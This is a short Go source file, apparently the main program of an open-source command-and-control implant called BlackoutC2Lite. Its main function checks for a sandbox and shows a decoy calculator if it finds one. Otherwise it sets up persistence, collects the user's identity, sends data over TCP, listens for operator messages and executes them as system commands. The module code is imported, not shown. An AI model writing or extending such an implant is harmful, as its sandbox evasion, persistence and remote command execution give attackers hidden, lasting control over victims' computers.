package main

import (
	"BlackoutC2Lite/Core/Transports/tcp"
	"BlackoutC2Lite/Modules/Execution/Whoami"
	"BlackoutC2Lite/Modules/persistence"

	"BlackoutC2Lite/Modules/Execution"
	"BlackoutC2Lite/Modules/Stealth/AntiSandbox"
	
	"fmt"
)

func main() {
	fmt.Println("hi this is open source c2 tool. this is a test.")
	if AntiSandbox.Checksandbox() {
		// yes its little evil .
		fmt.Println("oh...")
		AntiSandbox.Calulator()
	} else {
		persistence.Whatoswithpersistence()
		Whoami.Whoami()
		tcp.TcpSend()
		tcp.ConnectAndListen()
		// yes  ı know ı realy bad write
		commandsinputs := tcp.GetLastMessage().Text
		execution.CommandRunApp(commandsinputs)

		

	
	}
}